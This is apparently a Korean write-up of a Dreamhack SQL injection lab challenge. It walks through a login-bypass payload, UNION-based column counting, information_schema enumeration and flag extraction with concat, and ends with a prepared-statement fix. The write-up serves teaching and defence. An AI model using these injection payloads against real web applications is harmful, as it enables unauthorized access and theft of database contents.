# [Dreamhack] baby_union
 
| 항목 | 내용 |
|---|---|
| 플랫폼 | Dreamhack Wargame |
| 카테고리 | Web / SQL Injection |
| 난이도 | Silver4 |
 
## 문제 분석
```python
cur.execute(f"SELECT * FROM users WHERE uid='{uid}' and upw='{upw}';")
```
app.py 파일의 다음 코드를 보면 입력 폼이 uid, upw 두개가 존재한다.
```sql
admin' #
```
로그인 창에 다음과 같은 쿼리문을 입력하면 sqli를 통해 로그인 우회가 가능하다.
```python
data = cur.fetchall()
            if data:
                return render_template("user.html", data=data)

            else: return render_template("index.html", data="Wrong!")
```
그러나 로그인만 가능할 뿐 플래그값은 어디에도 없다.
위 코드를 통해 우리는 이번 문제는 로그인하면 플래그를 플래그를 주는 문제와는 다르다는 것을 알 수 있다.
따라서 우리는 UNION을 사용하여 데이터를 빼내서 플래그를 확인해야 한다.

## 취약점
입력한 데이터 자체를 다른 html페이지에 렌더링 해버리기 때문에 union sqli를 통해 데이터베이스의 다른 데이터를을 출력해낼 수 있게 된다.
 
## 풀이 과정
일단 플래그의 위치를 모르기 때문에 데이터베이스의 구조를 알아야 한다.
주어진 문제파일에 init.sql파일을 읽어보면
```sql
INSERT INTO fake_table_name (fake_col1, fake_col2, fake_col3, fake_col4) values ('flag is ', 'DH{sam','ple','flag}');
```
users 테이블 말고도 fake_table_name이란게 존재라고 그 안에 플래그 데이터가 4개의 컬럼에 나뉘어 저장되어 있는 것을 알 수 있다.
따라서 우리는 바로 union으로 플래그를 가져오자
```sql
' union select fake_col1, fake_col2, fake_col3, fake_col4 from fake_table_name #
```
어라? internal server error가 나온다....
그렇다면 init.sql에 적힌 내용이 실제 서버 DB와 다를 수 있으니, .sql을 맹신하지 말고 실제 DB 구조를 직접 확인해보자.
일단 우리가 이 sql파일을 모른다고 가정하고 풀어보자.
```sql
'union select 1, 2, 3, 4#
```
1, 2, 3 하나씩 늘려가며 실행되는 쿼리를 알아냄으로써 users테이블의 컬럼 개수를 알아낸다.
이는 컬럼수가 같아야 union select를 했을때 오류가 나지 않는 특성을 이용한 것이다.
따라서 users테이블의 컬럼수는 4개라는 것을 알아낼수 있다.
```sql
' union select 1, table_name, 3, 4 from information_schema.tables where table_schema='secret_db' #
```
information_schema를 통해 이 DB에 어떤 테이블이 존재하는지 알아내면

<img width="1093" height="197" alt="image" src="https://github.com/user-attachments/assets/c43914d8-ec8d-4438-99ad-1b285a9a4b78" />

init.sql에 보였던 fake_table_name은 실제 서버에는 없거나 가짜 플래그(DH{sample flag})만 든 미끼였고,
실제 플래그는 onlyflag 테이블에 존재한다는 것을 알 수 있다.

```sql
' union select 1, column_name, 3, 4 from information_schema.columns where table_name='fake_table_name' #
```
이제 이 테이블에 어떤 컬럼들이 있는지 알아내자.
다음과 같은 컬럼들이 존재한다.

<img width="1075" height="429" alt="image" src="https://github.com/user-attachments/assets/57a07280-9ceb-4ef4-8d6a-ab0e0fc7b25d" />

```sql
' union select sname, svalue, sflag, sclose from onlyflag #
```
이 컬럼들의 데이터를 확인해보자.
다음과 같이 플래그를 획득할 수 있다.
<img width="1447" height="136" alt="image" src="https://github.com/user-attachments/assets/6459c423-c309-48ae-a280-2f78ec2b082f" />


이렇게 해서 나뉘어진 플래그를 이어서 입력했더니 자꾸 틀렸다고 한다.
왜지

```sql
' union select concat(sname, svalue, sflag, sclose), 2, 3, 4 from onlyflag #
```
concat을 이용해서 붙여서 출력했더니 된다.

<img width="1604" height="141" alt="image" src="https://github.com/user-attachments/assets/e4cd048e-2c01-4419-8473-ec526ee51c5a" />

flag가 여러 컬럼에 쪼개져 저장돼 있어서, 각각 뽑으면 조각으로 나온다.
하나의 컬럼이 누락되어, 일부 플래그가 출력이 안되었던 것이다.

## 원리
전형적인 sqli에 대한 보안취약점을 가진 코드이다. sql 쿼리문을 입력하면 실행시키는 원리를 사용하여 union select를 이용해 다른 데이터베이스까지 조회하는 원리이다.
## 대응 방안
Prepared Statement로 입력을 데이터로만 취급하도록 코드를 변경해준다. -> UNION 삽입을 불가능 하도록
예)
```python
cur.execute("SELECT * FROM users WHERE uid=%s and upw=%s", (uid, upw))
```
## 배운 점
- .sql 파일만 믿으면 안 된다. information_schema로 실제 DB를 확인해야 한다.
- UNION은 컬럼 개수를 맞춰야 한다.
- flag가 여러 컬럼에 쪼개져서 나올수 있다. -> 그럴땐 concat으로
